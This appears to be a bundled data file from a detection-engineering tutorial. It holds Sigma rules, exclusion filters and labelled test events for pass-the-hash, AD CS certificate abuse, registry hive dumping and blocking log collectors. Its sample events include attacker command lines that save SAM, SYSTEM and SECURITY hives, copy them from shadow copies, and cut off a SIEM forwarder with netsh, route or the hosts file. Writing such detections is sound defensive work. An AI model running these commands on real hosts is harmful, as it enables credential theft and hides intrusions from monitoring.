    TargetUserName|endswith: '$'
  condition: not (convention or computer)
`],targets:[`splunk`,`esql`,`esql@ecs_windows`],events:`[
  {"_expect": true, "_note": "guessed default admin", "EventID": 4776, "Status": "0xc0000064", "TargetUserName": "administrator2", "Workstation": "WS-0417"},
  {"_expect": true, "_note": "guessed service account", "EventID": 4776, "Status": "0xc0000064", "TargetUserName": "svc_sql", "Workstation": "WS-0417"},
  {"_expect": true, "_note": "guessed database login", "EventID": 4776, "Status": "0xc0000064", "TargetUserName": "sqladmin", "Workstation": "WS-0417"},
  {"_expect": true, "_note": "Linux habit on Windows", "EventID": 4776, "Status": "0xc0000064", "TargetUserName": "root", "Workstation": "WS-0417"},
  {"_expect": false, "_note": "user typo", "EventID": 4776, "Status": "0xc0000064", "TargetUserName": "jsmtih", "Workstation": "WS-0233"},
  {"_expect": false, "_note": "deleted account, real convention", "EventID": 4776, "Status": "0xc0000064", "TargetUserName": "svc-backup", "Workstation": "APP-02"},
  {"_expect": false, "_note": "real admin, wrong password", "EventID": 4776, "Status": "0xc000006a", "TargetUserName": "administrator", "Workstation": "WS-0233"},
  {"_expect": false, "_note": "computer account of a retired SQL server", "EventID": 4776, "Status": "0xc0000064", "TargetUserName": "SQL01$", "Workstation": "APP-02"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`queries-for-missing-tables`,text:`Queries for missing tables`},title:`Query for a non-existent credential table`,rule:`title: Query for a non-existent credential table
logsource:
  product: postgresql
  service: postgresql
detection:
  selection:
    state_code: '42P01'
  credential_shaped:
    statement|contains:
      - 'credential'
      - 'secret'
      - 'password'
      - 'api_key'
      - 'token'
  condition: selection and credential_shaped
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`],events:`[
  {"_expect": true, "_note": "agent assumes a langflow-style table", "error_severity": "ERROR", "state_code": "42P01", "message": "relation \\"credential\\" does not exist", "statement": "SELECT * FROM credential", "user": "app", "remote_host": "198.51.100.23"},
  {"_expect": true, "_note": "guessed key table", "error_severity": "ERROR", "state_code": "42P01", "message": "relation \\"api_keys\\" does not exist", "statement": "SELECT name, value FROM api_keys", "user": "app", "remote_host": "198.51.100.23"},
  {"_expect": false, "_note": "app bug before a migration ran", "error_severity": "ERROR", "state_code": "42P01", "message": "relation \\"invoice_lines\\" does not exist", "statement": "SELECT * FROM invoice_lines WHERE id = $1", "user": "app", "remote_host": "192.0.2.15"},
  {"_expect": false, "_note": "missing column, real table", "error_severity": "ERROR", "state_code": "42703", "message": "column \\"token\\" does not exist", "statement": "SELECT token FROM sessions", "user": "app", "remote_host": "192.0.2.15"}
]
`}],"deeper/pass-the-hash":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`NewCredentials logon with seclogo`,rule:`title: NewCredentials logon with seclogo
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    LogonType: '9'
    LogonProcessName: seclogo
  filter_admins:
    TargetUserName|startswith: 'adm_'
  condition: selection and not filter_admins
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker in jsmith's session passes adm_jdoe's hash with Mimikatz", "EventID": 4624, "LogonType": "9", "LogonProcessName": "seclogo", "AuthenticationPackageName": "Negotiate", "TargetUserName": "jsmith", "TargetOutboundUserName": "adm_jdoe", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "Jane Doe runs a console as adm_jdoe with runas /netonly on her own workstation", "EventID": 4624, "LogonType": "9", "LogonProcessName": "seclogo", "AuthenticationPackageName": "Negotiate", "TargetUserName": "jdoe", "TargetOutboundUserName": "adm_jdoe", "Computer": "WS17.contoso.com"},
  {"_expect": false, "_note": "A user logs on interactively", "EventID": 4624, "LogonType": "2", "LogonProcessName": "User32", "AuthenticationPackageName": "Negotiate", "TargetUserName": "amoss", "TargetOutboundUserName": "-", "Computer": "WS05.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`NewCredentials logon with seclogo`,rule:`title: NewCredentials logon with seclogo
id: 2e8b4c17-5a9d-4f60-b3e2-7c1d9a4f8e05
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    LogonType: '9'
    LogonProcessName: seclogo
  condition: selection
level: high
`,pipelines:[],filters:[`title: Contoso admins use runas /netonly from their own workstations
logsource:
  product: windows
  service: security
filter:
  rules:
    - 2e8b4c17-5a9d-4f60-b3e2-7c1d9a4f8e05 # NewCredentials logon with seclogo
  selection:
    TargetUserName: jdoe
    TargetOutboundUserName: adm_jdoe
    Computer: WS17.contoso.com
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker in jsmith's session passes adm_jdoe's hash with Mimikatz", "EventID": 4624, "LogonType": "9", "LogonProcessName": "seclogo", "AuthenticationPackageName": "Negotiate", "TargetUserName": "jsmith", "TargetOutboundUserName": "adm_jdoe", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "Jane Doe runs a console as adm_jdoe with runas /netonly on her own workstation", "EventID": 4624, "LogonType": "9", "LogonProcessName": "seclogo", "AuthenticationPackageName": "Negotiate", "TargetUserName": "jdoe", "TargetOutboundUserName": "adm_jdoe", "Computer": "WS17.contoso.com"},
  {"_expect": false, "_note": "A user logs on interactively", "EventID": 4624, "LogonType": "2", "LogonProcessName": "User32", "AuthenticationPackageName": "Negotiate", "TargetUserName": "amoss", "TargetOutboundUserName": "-", "Computer": "WS05.contoso.com"},
  {"_expect": true, "_note": "An attacker who stole Jane's session passes another admin's hash from her workstation", "EventID": 4624, "LogonType": "9", "LogonProcessName": "seclogo", "AuthenticationPackageName": "Negotiate", "TargetUserName": "jdoe", "TargetOutboundUserName": "adm_pkhan", "Computer": "WS17.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`passing-the-hash-from-outside`,text:`Passing the hash from outside`},title:`NTLM network logon by an admin account`,rule:`title: NTLM network logon by an admin account
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    LogonType: '3'
    AuthenticationPackageName: NTLM
    TargetUserName|startswith: 'adm_'
  filter_anonymous:
    TargetUserName: 'ANONYMOUS LOGON'
  condition: selection and not filter_anonymous
level: low
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Impacket wmiexec reaches FS01 as adm_jdoe with a passed hash", "EventID": 4624, "LogonType": "3", "AuthenticationPackageName": "NTLM", "TargetUserName": "adm_jdoe", "IpAddress": "198.51.100.40", "Computer": "FS01.contoso.com"},
  {"_expect": false, "_note": "Jane opens a share on FS01 with Kerberos", "EventID": 4624, "LogonType": "3", "AuthenticationPackageName": "Kerberos", "TargetUserName": "adm_jdoe", "IpAddress": "192.0.2.17", "Computer": "FS01.contoso.com"},
  {"_expect": false, "_note": "A scanner sends a file to FS01 with NTLM", "EventID": 4624, "LogonType": "3", "AuthenticationPackageName": "NTLM", "TargetUserName": "svc_scanfeed", "IpAddress": "192.0.2.80", "Computer": "FS01.contoso.com"}
]
`}],"deeper/adcs-abuse":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Certificate issued with a requested SAN`,rule:`title: Certificate issued with a requested SAN
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4887
    Attributes|contains: 'SAN:'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Certipy requests an ESC1 certificate for administrator", "EventID": 4887, "Computer": "ca01.contoso.com", "RequestId": "4611", "Requester": "CONTOSO\\\\jdoe", "Attributes": "CertificateTemplate:VPNUser\\nSAN:upn=administrator@contoso.com", "Subject": "CN=jdoe"},
  {"_expect": true, "_note": "Certify requests an ESC1 certificate with /altname, which puts the SAN in the CSR extension", "EventID": 4887, "Computer": "ca01.contoso.com", "RequestId": "4612", "Requester": "CONTOSO\\\\jdoe", "Attributes": "", "Subject": "CN=jdoe, CN=Users, DC=contoso, DC=com"},
  {"_expect": true, "_note": "Certipy relays DC01's NTLM logon to web enrollment and requests a DomainController certificate", "EventID": 4887, "Computer": "ca01.contoso.com", "RequestId": "4613", "Requester": "CONTOSO\\\\DC01$", "Attributes": "CertificateTemplate:DomainController", "Subject": "CN=DC01.contoso.com"},
  {"_expect": false, "_note": "An admin requests a web server certificate with certreq -attrib", "EventID": 4887, "Computer": "ca01.contoso.com", "RequestId": "4614", "Requester": "CONTOSO\\\\adm_web", "Attributes": "CertificateTemplate:WebServer\\nSAN:dns=intranet.contoso.com", "Subject": "CN=intranet.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Kerberos TGT requested with a certificate`,rule:`title: Kerberos TGT requested with a certificate
id: 7d3f9b62-4c1e-4a8d-9e57-2b6a0c8f1d34
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4768
    Status: '0x0'
    PreAuthType: '16'
  filter_main_local:
    IpAddress: '::1'
  condition: selection and not filter_main_local
level: high
`,pipelines:[],filters:[`title: Smart card logons from the smart card CA
logsource:
  product: windows
  service: security
filter:
  rules:
    - 7d3f9b62-4c1e-4a8d-9e57-2b6a0c8f1d34 # Kerberos TGT requested with a certificate
  smartcard_ca:
    CertIssuerName: 'contoso-SCARD-CA'
  condition: not smartcard_ca
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "The attacker trades the ESC1 certificate for a TGT as administrator", "EventID": 4768, "Computer": "dc01.contoso.com", "TargetUserName": "administrator", "TargetDomainName": "CONTOSO", "Status": "0x0", "PreAuthType": "16", "IpAddress": "::ffff:192.0.2.15", "CertIssuerName": "contoso-CA01-CA", "CertSerialNumber": "55000011fb021b79cf7276c2de0000000011fb", "CertThumbprint": "a3c1e5f7b9d24680a1b3c5d7e9f0a2b4c6d8e0f1"},
  {"_expect": true, "_note": "The attacker uses the relayed DomainController certificate as DC01$ from a workstation", "EventID": 4768, "Computer": "dc02.contoso.com", "TargetUserName": "DC01$", "TargetDomainName": "CONTOSO", "Status": "0x0", "PreAuthType": "16", "IpAddress": "::ffff:192.0.2.15", "CertIssuerName": "contoso-CA01-CA", "CertSerialNumber": "55000011fc11aa22bb33cc44dd0000000011fc", "CertThumbprint": "b4d2f6a8c0e35791b2c4d6e8f0a1b3c5d7e9f2a3"},
  {"_expect": false, "_note": "A tier 0 admin signs in with a smart card issued by the smart card CA", "EventID": 4768, "Computer": "dc01.contoso.com", "TargetUserName": "adm_jsmith", "TargetDomainName": "CONTOSO", "Status": "0x0", "PreAuthType": "16", "IpAddress": "::ffff:198.51.100.20", "CertIssuerName": "contoso-SCARD-CA", "CertSerialNumber": "2b000000a1b2c3d4e5f60718000000000a1", "CertThumbprint": "c5e3a7b9d1f46802c3d5e7f9a1b2c4d6e8f0a3b4"},
  {"_expect": false, "_note": "DC01 requests its own ticket locally", "EventID": 4768, "Computer": "dc01.contoso.com", "TargetUserName": "DC01$", "TargetDomainName": "CONTOSO", "Status": "0x0", "PreAuthType": "16", "IpAddress": "::1", "CertIssuerName": "contoso-CA01-CA", "CertSerialNumber": "55000000aa11bb22cc33dd440000000000aa", "CertThumbprint": "d6f4b8c0e2a57913d4e6f8a0b2c3d5e7f9a1b4c5"},
  {"_expect": false, "_note": "A normal password logon", "EventID": 4768, "Computer": "dc01.contoso.com", "TargetUserName": "jdoe", "TargetDomainName": "CONTOSO", "Status": "0x0", "PreAuthType": "2", "IpAddress": "::ffff:198.51.100.31", "CertIssuerName": "", "CertSerialNumber": "", "CertThumbprint": ""}
]
`}],"deeper/hive-dumps":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`SAM hive saved with reg.exe`,rule:`title: SAM hive saved with reg.exe
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\reg.exe'
    CommandLine|contains: 'save hklm\\sam'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker saves the SAM hive to the Windows temp folder", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "reg save HKLM\\\\SAM C:\\\\Windows\\\\Temp\\\\sam.save"},
  {"_expect": true, "_note": "The same attacker saves the SYSTEM hive for the boot key", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "reg save HKLM\\\\SYSTEM C:\\\\Windows\\\\Temp\\\\system.save"},
  {"_expect": true, "_note": "An attacker uses the long root name and quotes for the SECURITY hive", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "reg.exe save \\"HKEY_LOCAL_MACHINE\\\\SECURITY\\" C:\\\\Users\\\\Public\\\\sec.hiv /y"},
  {"_expect": true, "_note": "An attacker runs a renamed copy of reg.exe from ProgramData", "Image": "C:\\\\ProgramData\\\\svc.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "svc.exe save HKLM\\\\SAM C:\\\\ProgramData\\\\s.dat"},
  {"_expect": true, "_note": "An attacker copies the SAM file out of a shadow copy", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "cmd.exe /c copy \\\\\\\\?\\\\GLOBALROOT\\\\Device\\\\HarddiskVolumeShadowCopy3\\\\Windows\\\\System32\\\\config\\\\SAM C:\\\\Users\\\\Public\\\\s"},
  {"_expect": false, "_note": "An admin reads a service's start type", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "reg query HKLM\\\\SYSTEM\\\\CurrentControlSet\\\\Services\\\\Spooler /v Start"},
  {"_expect": false, "_note": "A packaging script saves an application's settings key", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "reg save HKLM\\\\SOFTWARE\\\\Contoso\\\\Viewer C:\\\\Build\\\\viewer.hiv"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Sensitive registry hive dumped`,rule:`title: Sensitive registry hive dumped
id: 0c7a5e21-9d4b-4f3e-8a61-2b5f7c9d1e84
logsource:
  product: windows
  category: process_creation
detection:
  selection_reg_img:
    - Image|endswith: '\\reg.exe'
    - OriginalFileName: 'reg.exe'
  selection_reg_verb:
    CommandLine|contains:
      - ' save '
      - ' export '
  selection_reg_hive:
    CommandLine|contains:
      - 'hklm\\sam'
      - 'hklm\\system'
      - 'hklm\\security'
      - 'hkey_local_machine\\sam'
      - 'hkey_local_machine\\system'
      - 'hkey_local_machine\\security'
  selection_vss_device:
    CommandLine|contains: 'GLOBALROOT\\Device\\HarddiskVolumeShadowCopy'
  selection_vss_file:
    CommandLine|contains:
      - '\\config\\SAM'
      - '\\config\\SYSTEM'
      - '\\config\\SECURITY'
  selection_esent_img:
    - Image|endswith: '\\esentutl.exe'
    - OriginalFileName: 'esentutl.exe'
  selection_esent_cli:
    CommandLine|contains|all:
      - '/vss'
      - '\\config\\'
  condition: all of selection_reg_* or all of selection_vss_* or all of selection_esent_*
level: high
`,pipelines:[],filters:[`title: Contoso backup agent saves hives
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 0c7a5e21-9d4b-4f3e-8a61-2b5f7c9d1e84 # Sensitive registry hive dumped
  selection:
    ParentImage: 'C:\\Program Files\\Contoso\\Backup\\cbagent.exe'
    CommandLine|endswith: ' D:\\BMR\\system.hiv /y'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker saves the SAM hive to the Windows temp folder", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "reg save HKLM\\\\SAM C:\\\\Windows\\\\Temp\\\\sam.save"},
  {"_expect": true, "_note": "The same attacker saves the SYSTEM hive for the boot key", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "reg save HKLM\\\\SYSTEM C:\\\\Windows\\\\Temp\\\\system.save"},
  {"_expect": true, "_note": "An attacker uses the long root name and quotes for the SECURITY hive", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "reg.exe save \\"HKEY_LOCAL_MACHINE\\\\SECURITY\\" C:\\\\Users\\\\Public\\\\sec.hiv /y"},
  {"_expect": true, "_note": "An attacker runs a renamed copy of reg.exe from ProgramData", "Image": "C:\\\\ProgramData\\\\svc.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "svc.exe save HKLM\\\\SAM C:\\\\ProgramData\\\\s.dat"},
  {"_expect": true, "_note": "An attacker copies the SAM file out of a shadow copy", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "cmd.exe /c copy \\\\\\\\?\\\\GLOBALROOT\\\\Device\\\\HarddiskVolumeShadowCopy3\\\\Windows\\\\System32\\\\config\\\\SAM C:\\\\Users\\\\Public\\\\s"},
  {"_expect": true, "_note": "An attacker copies the locked SAM file through a snapshot with esentutl", "Image": "C:\\\\Windows\\\\System32\\\\esentutl.exe", "OriginalFileName": "esentutl.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "esentutl.exe /y /vss C:\\\\Windows\\\\System32\\\\config\\\\SAM /d C:\\\\Users\\\\Public\\\\s.dat"},
  {"_expect": false, "_note": "An admin reads a service's start type", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "reg query HKLM\\\\SYSTEM\\\\CurrentControlSet\\\\Services\\\\Spooler /v Start"},
  {"_expect": false, "_note": "A packaging script saves an application's settings key", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "reg save HKLM\\\\SOFTWARE\\\\Contoso\\\\Viewer C:\\\\Build\\\\viewer.hiv"},
  {"_expect": false, "_note": "The Contoso backup agent saves the SYSTEM hive for bare-metal restore", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Backup\\\\cbagent.exe", "CommandLine": "reg.exe save HKLM\\\\SYSTEM D:\\\\BMR\\\\system.hiv /y"},
  {"_expect": true, "_note": "An attacker uses the backup agent's remote command feature to save SAM to a share", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Backup\\\\cbagent.exe", "CommandLine": "reg.exe save HKLM\\\\SAM \\\\\\\\192.0.2.50\\\\drop\\\\sam.hiv /y"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`routes-the-rule-misses`,text:`Routes the rule misses`},title:`Registry hive saved to Windows Temp over Remote Registry`,rule:`title: Registry hive saved to Windows Temp over Remote Registry
logsource:
  product: windows
  category: file_event
detection:
  selection:
    Image|endswith: '\\svchost.exe'
    TargetFilename|re: '^C:\\\\Windows\\\\Temp\\\\[A-Za-z]{8}\\.tmp$'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "secretsdump makes Remote Registry save the SAM hive", "EventID": 11, "Image": "C:\\\\Windows\\\\system32\\\\svchost.exe", "TargetFilename": "C:\\\\Windows\\\\Temp\\\\hYqXeLwB.tmp"},
  {"_expect": false, "_note": "Defender's signature updater writes a temp file with a longer name", "EventID": 11, "Image": "C:\\\\Windows\\\\system32\\\\svchost.exe", "TargetFilename": "C:\\\\Windows\\\\Temp\\\\MpSigStub-0412.tmp"},
  {"_expect": false, "_note": "An installer writes an eight-letter temp file", "EventID": 11, "Image": "C:\\\\Windows\\\\Temp\\\\setup.exe", "TargetFilename": "C:\\\\Windows\\\\Temp\\\\AbCdEfGh.tmp"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`routes-the-rule-misses`,text:`Routes the rule misses`},title:`Hive read back over ADMIN$ by secretsdump`,rule:`title: Hive read back over ADMIN$ by secretsdump
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 5145
    ShareName|endswith: '\\ADMIN$'
    RelativeTargetName|re: '^Temp\\\\[A-Za-z]{8}\\.tmp$'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "secretsdump reads the saved SAM hive back through ADMIN$", "EventID": 5145, "ShareName": "\\\\\\\\*\\\\ADMIN$", "RelativeTargetName": "Temp\\\\hYqXeLwB.tmp", "IpAddress": "192.0.2.50"},
  {"_expect": false, "_note": "An older secretsdump path that the SigmaHQ rule targets", "EventID": 5145, "ShareName": "\\\\\\\\*\\\\ADMIN$", "RelativeTargetName": "SYSTEM32\\\\hYqXeLwB.tmp", "IpAddress": "192.0.2.50"},
  {"_expect": false, "_note": "A deployment tool copies an installer through ADMIN$", "EventID": 5145, "ShareName": "\\\\\\\\*\\\\ADMIN$", "RelativeTargetName": "Temp\\\\ContosoAgentSetup.msi", "IpAddress": "198.51.100.20"}
]
`}],"deeper/silent-hosts":[{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`firewall-rule-event-2004`,text:`Firewall rule event 2004`},title:`Outbound block rule added to Windows Firewall`,rule:`title: Outbound block rule added to Windows Firewall
logsource:
  product: windows
  service: firewall-as
detection:
  selection:
    EventID:
      - 2004
      - 2071
      - 2097
    Direction: 2
    Action: 2
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker adds an outbound block named like an update rule", "EventID": 2097, "RuleName": "Windows Update", "Direction": 2, "Action": 2, "RemoteAddresses": "192.0.2.10", "Computer": "ws01.contoso.com"},
  {"_expect": false, "_note": "A VPN installer adds an inbound allow rule", "EventID": 2004, "RuleName": "Contoso VPN", "Direction": 1, "Action": 3, "RemoteAddresses": "*", "Computer": "ws01.contoso.com"},
  {"_expect": false, "_note": "A hardening baseline blocks inbound SMB", "EventID": 2004, "RuleName": "Block SMB in", "Direction": 1, "Action": 2, "RemoteAddresses": "*", "Computer": "ws01.contoso.com"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`matching-the-collector-address`,text:`Matching the collector address`},title:`Log collector blocked from the command line`,rule:`title: Log collector blocked from the command line
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\\netsh.exe'
      - '\\route.exe'
      - '\\powershell.exe'
      - '\\pwsh.exe'
  selection_collector:
    CommandLine|contains: '192.0.2.10'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker blocks the collector address with netsh", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "OriginalFileName": "netsh.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "netsh advfirewall firewall add rule name=\\"Windows Update\\" dir=out action=block remoteip=192.0.2.10"},
  {"_expect": true, "_note": "An attacker blocks the collector address with PowerShell", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "powershell.exe -c \\"New-NetFirewallRule -DisplayName WU -Direction Outbound -RemoteAddress 192.0.2.10 -Action Block\\""},
  {"_expect": true, "_note": "An attacker routes the collector address to nowhere", "Image": "C:\\\\Windows\\\\System32\\\\ROUTE.EXE", "OriginalFileName": "ROUTE.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "route add 192.0.2.10 mask 255.255.255.255 127.0.0.1"},
  {"_expect": true, "_note": "An attacker blocks the forwarder port and never names the collector", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "OriginalFileName": "netsh.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "netsh advfirewall firewall add rule name=\\"Windows Update\\" dir=out action=block protocol=TCP remoteport=9997"},
  {"_expect": true, "_note": "An attacker points the collector name at localhost in the hosts file", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "CommandLine": "cmd.exe /c echo 127.0.0.1 siem.example.com >> C:\\\\Windows\\\\System32\\\\drivers\\\\etc\\\\hosts"},
  {"_expect": false, "_note": "An administrator lists the outbound firewall rules", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "OriginalFileName": "netsh.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "netsh advfirewall firewall show rule name=all dir=out"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`matching-block-actions-and-names`,text:`Matching block actions and names`},title:`Log collector blocked from the command line`,rule:`title: Log collector blocked from the command line
id: 4f1c2a8e-7b3d-4e6a-9c51-0d8e2b6f3a17
logsource:
  product: windows
  category: process_creation
detection:
  selection_netsh_img:
    - Image|endswith: '\\netsh.exe'
    - OriginalFileName: 'netsh.exe'
  selection_netsh_cli:
    CommandLine|contains|all:
      - 'dir=out'
      - 'action=block'
  selection_powershell:
    CommandLine|contains|all:
      - 'New-NetFirewallRule'
      - 'Outbound'
      - 'Block'
  selection_collector:
    CommandLine|contains:
      - '192.0.2.10'
      - 'siem.example.com'
  condition: all of selection_netsh_* or selection_powershell or selection_collector
level: high
`,pipelines:[],filters:[`title: SCCM opens the forwarder port
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 4f1c2a8e-7b3d-4e6a-9c51-0d8e2b6f3a17 # Log collector blocked from the command line
  selection:
    ParentImage: 'C:\\Windows\\CCM\\CcmExec.exe'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker blocks the collector address with netsh", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "OriginalFileName": "netsh.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "netsh advfirewall firewall add rule name=\\"Windows Update\\" dir=out action=block remoteip=192.0.2.10"},
  {"_expect": true, "_note": "An attacker blocks the collector address with PowerShell", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "powershell.exe -c \\"New-NetFirewallRule -DisplayName WU -Direction Outbound -RemoteAddress 192.0.2.10 -Action Block\\""},
  {"_expect": true, "_note": "An attacker routes the collector address to nowhere", "Image": "C:\\\\Windows\\\\System32\\\\ROUTE.EXE", "OriginalFileName": "ROUTE.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "route add 192.0.2.10 mask 255.255.255.255 127.0.0.1"},
